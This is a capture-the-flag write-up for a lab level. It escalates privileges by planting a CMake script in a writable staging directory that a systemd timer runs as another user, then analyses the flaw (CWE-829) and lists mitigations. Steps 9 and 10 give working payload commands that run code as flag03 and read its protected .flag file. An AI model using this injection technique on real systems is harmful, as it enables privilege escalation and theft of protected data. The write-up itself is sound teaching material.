# Level 03

## Step 1: Searching for files owned by flag03

```bash
find / -user flag03 -type f 2>/dev/null
```

### Explanation

- `/` — starts the search from the root directory.
- `-user flag03` — filters files by owner.
- `-type f` — searches only for regular files.
- `2>/dev/null` — suppresses error messages.

### Output

```text
/opt/snowcrash/level03/CMakeLists.txt
```

### Findings

The search revealed a CMake configuration file owned
by the `flag03` user.

I decided to investigate its permissions and contents.

## Step 2: Examining file permissions

```bash
ls -la /opt/snowcrash/level03/CMakeLists.txt
```

### Explanation

- `-l` — displays detailed file information.
- `-a` — includes hidden files.

### Output

```text
-rw-r----- 1 flag03 level03 2327 Jun 9 19:03 /opt/snowcrash/level03/CMakeLists.txt
```

### Findings

- **Owner:** `flag03`
- **Group:** `level03`
- **Size:** 2327 bytes
- **Permissions:** `640`

### Permissions analysis

- `-` — indicates a regular file.
- `rw-` — the owner has read and write permissions.
- `r--` — group members have read permission.
- `---` — other users have no permissions.

The file is readable but not writable by members
of the `level03` group.

## Step 3: Examining the CMake configuration

```bash
cat /opt/snowcrash/level03/CMakeLists.txt
```

CMake is a tool used to configure and manage software
build processes. It also supports script execution.

While examining the contents of `CMakeLists.txt`,
I discovered references to an application named Burbclave.

One particularly interesting instruction was the
`include()` directive referencing an external
`build.cmake` script.

### Explanation

- `set()` — defines a CMake variable.
- `${VARIABLE}` — references the value of a variable.
- `include()` — loads and processes another CMake script.

### Findings

The CMake configuration depends on an external script.

This creates a potential security risk if the included
script is located in a directory writable by an
unprivileged user.

I decided to investigate the Burbclave application
and its execution environment.

## Step 4: Searching for Burbclave-related files and directories

After discovering references to Burbclave in the CMake
configuration, I decided to search the filesystem for
files and directories associated with this application.

```bash
find / -iname '*burbclave*' 2>/dev/null
```

### Explanation

- `find` — searches for files and directories.
- `/` — starts the search from the root directory.
- `-iname` — performs a case-insensitive name search.
- `'*burbclave*'` — matches any name containing `burbclave`,
  regardless of its position in the name.
- `2>/dev/null` — redirects standard error to `/dev/null`,
  suppressing error messages such as "Permission denied".

### Output

```text
/var/lib/burbclave
/etc/systemd/system/burbclave.timer
/etc/systemd/system/burbclave.service
/etc/systemd/system/timers.target.wants/burbclave.timer
/etc/burbclave
```

### Findings

The search revealed several components associated with
the Burbclave application:

- `/var/lib/burbclave` — application state directory.
- `/etc/burbclave` — application configuration directory.
- `burbclave.service` — systemd service unit file.
- `burbclave.timer` — systemd timer unit file.
- `timers.target.wants/burbclave.timer` — an entry suggesting
  that the timer is enabled.

The most interesting discoveries are the systemd service
and timer files, which suggest that Burbclave may perform
scheduled background tasks.

### Next step

I decided to examine the service and timer configurations
to understand how the application is executed, under which
user account, and how frequently.

## Step 5: Examining the systemd service

```bash
systemctl cat burbclave.service
```

### Explanation

- `systemctl` — manages and inspects systemd units.
- `cat` — displays the contents of unit configuration files.
- `burbclave.service` — the service being investigated.

### Output

```ini
[Unit]
Description=Burbclave build runner (one-shot)
After=network.target

[Service]
Type=oneshot
User=flag03
ExecStart=/usr/bin/cmake -P /opt/snowcrash/level03/CMakeLists.txt
StandardOutput=null
StandardError=null
```

### Findings

| Directive | Description |
|-----------|-------------|
| `After=network.target` | Specifies startup ordering. |
| `Type=oneshot` | Executes a task and normally terminates after completion. |
| `User=flag03` | Runs the service under the flag03 account. |
| `ExecStart` | Specifies the command executed by the service. |
| `StandardOutput=null` | Discards standard output. |
| `StandardError=null` | Discards standard error. |

The most important directives are `User` and `ExecStart`.

The `-P` option instructs CMake to execute a script
without performing a normal build configuration.

The service therefore processes `CMakeLists.txt`
under the `flag03` account.

This establishes a security boundary between the
`level03` user and the `flag03` service account.

## Step 6: Examining the systemd timer

```bash
systemctl cat burbclave.timer
```

### Output

```ini
[Unit]
Description=Burbclave build runner timer - runs every minute

[Timer]
OnBootSec=30s
OnUnitActiveSec=60s
AccuracySec=1s
Unit=burbclave.service

[Install]
WantedBy=timers.target
```

### Explanation

- `OnBootSec=30s` — schedules the initial activation
  30 seconds after system boot.
- `OnUnitActiveSec=60s` — schedules subsequent activations
  relative to the previous service activation.
- `AccuracySec=1s` — specifies the timer accuracy window.
- `Unit=burbclave.service` — specifies the service
  activated by the timer.
- `WantedBy=timers.target` — associates the timer with
  the systemd timers target when enabled.

### Findings

The Burbclave service is configured to execute
periodically when its timer is active.

Consequently, its CMake configuration can be processed
automatically under the `flag03` account.

## Step 7: Examining the Burbclave directories

```bash
ls -la /var/lib/burbclave/
ls -la /var/lib/burbclave/staging/
```

### Output

```text
drwxrwxr-x 3 root burbclave 4096 Jun 9 19:03 .
drwxr-xr-x 46 root root 4096 Nov 10 11:09 ..
drwxrwxr-x 2 root burbclave 4096 Jun 9 19:03 staging
```

The staging directory was initially empty.

### Permissions analysis

- **Owner:** `root`
- **Group:** `burbclave`
- **Permissions:** `775`

The permission string `drwxrwxr-x` means:

- `d` — indicates a directory.
- `rwx` — the owner can read, write, and traverse it.
- `rwx` — group members can read, write, and traverse it.
- `r-x` — other users can read and traverse it.

### Findings

The staging directory is writable by members of
the `burbclave` group.

The subsequent investigation demonstrated that the
`level03` user could create files in this directory.

This is significant because the trusted CMake
configuration references an external script.

## Step 8: Examining the target user's home directory

```bash
ls -ld /home/flag03
```

### Explanation

- `-l` — displays detailed directory information.
- `-d` — displays information about the directory itself
  rather than listing its contents.

### Output

```text
drwxr-x--- 2 flag03 flag03 4096 Jun 9 19:03 /home/flag03
```

### Findings

- **Owner:** `flag03`
- **Group:** `flag03`
- **Permissions:** `750`

The directory is accessible to its owner and members
of the `flag03` group.

Other users have no permissions.

This demonstrates the access restrictions protecting
the target user's home directory.

## Step 9: Verifying the execution of external CMake instructions

To verify the vulnerability, I created a CMake script
in the Burbclave staging directory.

The purpose of this test was to determine whether
the scheduled service would process instructions
supplied by the `level03` user.

```bash
printf '%s\n' 'execute_process(COMMAND /bin/ls -la /home/flag03 OUTPUT_FILE /tmp/level03_listing)' > /var/lib/burbclave/staging/build.cmake
```

### Shell mechanisms

- `printf` — generates formatted text.
- `%s` — formats an argument as a string.
- `\n` — inserts a newline.
- `>` — redirects standard output to a file,
  replacing its previous contents.
- Single quotes — preserve the literal contents
  of the enclosed string.

### CMake mechanisms

- `execute_process()` — executes an external program.
- `COMMAND` — specifies the program and its arguments.
- `OUTPUT_FILE` — redirects the program's standard
  output to a file.

### Findings

The test was designed to verify whether externally
supplied instructions could be processed using
the permissions of the `flag03` service account.

The security issue is that the instructions originate
from a location controlled by a less privileged user.

## Step 10: Recovering the flag

The final test used CMake file operations to
demonstrate the security impact of the vulnerability.

```bash
printf '%s\n' 'file(READ "/home/flag03/.flag" FLAG_CONTENT)' 'file(WRITE "/tmp/level03_flag_output" "${FLAG_CONTENT}")' > /var/lib/burbclave/staging/build.cmake
cat /tmp/level03_flag_output
```

### Explanation

- `file(READ ...)` — reads the contents of a file
  into a CMake variable.
- `file(WRITE ...)` — writes data into a file.
- `${FLAG_CONTENT}` — references the value stored
  in the CMake variable named `FLAG_CONTENT`.

### Findings

The successful recovery of the flag confirmed that
the scheduled service could access protected information
on behalf of the `level03` user.

The recovered flag is stored separately in the
`level03/flag` file.

### Conclusion

The flag was successfully recovered by exploiting
an insecure trust relationship between a systemd
service and an externally supplied CMake script.

The service processed user-controlled instructions
under the `flag03` account.

## Vulnerability

### Execution of Untrusted Code by a Privileged Service

**Primary classification:** CWE-829

**Related classifications:** CWE-732, CWE-94

The vulnerability consists of a trusted service
processing externally supplied CMake instructions
without adequately protecting their source.

The Burbclave service runs under the `flag03` account
while trusting a script that can be controlled
by the less privileged `level03` user.

This allows operations to be performed using
permissions unavailable to the original user.

The vulnerability is not caused by CMake itself,
but by its insecure use within the service configuration.

### Root cause

- A trusted service includes an externally supplied script.
- Insufficient restrictions on the staging directory.
- Failure to separate trusted code from user-controlled data.
- Lack of integrity verification for included scripts.
- Execution of untrusted instructions under another
  user account.

### Security impact

- Local privilege escalation.
- Unauthorized code execution in the service context.
- Unauthorized access to protected files.
- Potential modification of service-accessible data.
- Loss of confidentiality and integrity.

### Mitigation

- Prevent unprivileged users from modifying scripts
  executed by trusted services.
- Apply restrictive file and directory permissions.
- Store trusted scripts in protected directories.
- Separate executable instructions from user-controlled data.
- Verify the ownership and integrity of included scripts.
- Apply the principle of least privilege.
- Use appropriate systemd service isolation mechanisms.

## Conclusion

This level demonstrates the security risks of executing
untrusted scripts under a different user account.

Although the main CMake configuration file was protected
against modification by the `level03` user, the external
script it depended on was not adequately protected.

Protecting the main configuration file alone is
insufficient if its dependencies remain under the
control of an unprivileged user.

The vulnerability resulted in local privilege escalation
and the disclosure of protected information.

## References

### Vulnerability classifications

- [CWE-829: Inclusion of Functionality from Untrusted Control Sphere](https://cwe.mitre.org/data/definitions/829.html)
- [CWE-732: Incorrect Permission Assignment for Critical Resource](https://cwe.mitre.org/data/definitions/732.html)
- [CWE-94: Improper Control of Generation of Code](https://cwe.mitre.org/data/definitions/94.html)

### CMake documentation

- [CMake command-line documentation](https://cmake.org/cmake/help/latest/manual/cmake.1.html)
- [CMake set()](https://cmake.org/cmake/help/latest/command/set.html)
- [CMake include()](https://cmake.org/cmake/help/latest/command/include.html)
- [CMake execute_process()](https://cmake.org/cmake/help/latest/command/execute_process.html)
- [CMake file()](https://cmake.org/cmake/help/latest/command/file.html)

### Systemd documentation

- [systemctl](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html)
- [systemd.service](https://www.freedesktop.org/software/systemd/man/latest/systemd.service.html)
- [systemd.timer](https://www.freedesktop.org/software/systemd/man/latest/systemd.timer.html)
- [systemd.exec](https://www.freedesktop.org/software/systemd/man/latest/systemd.exec.html)
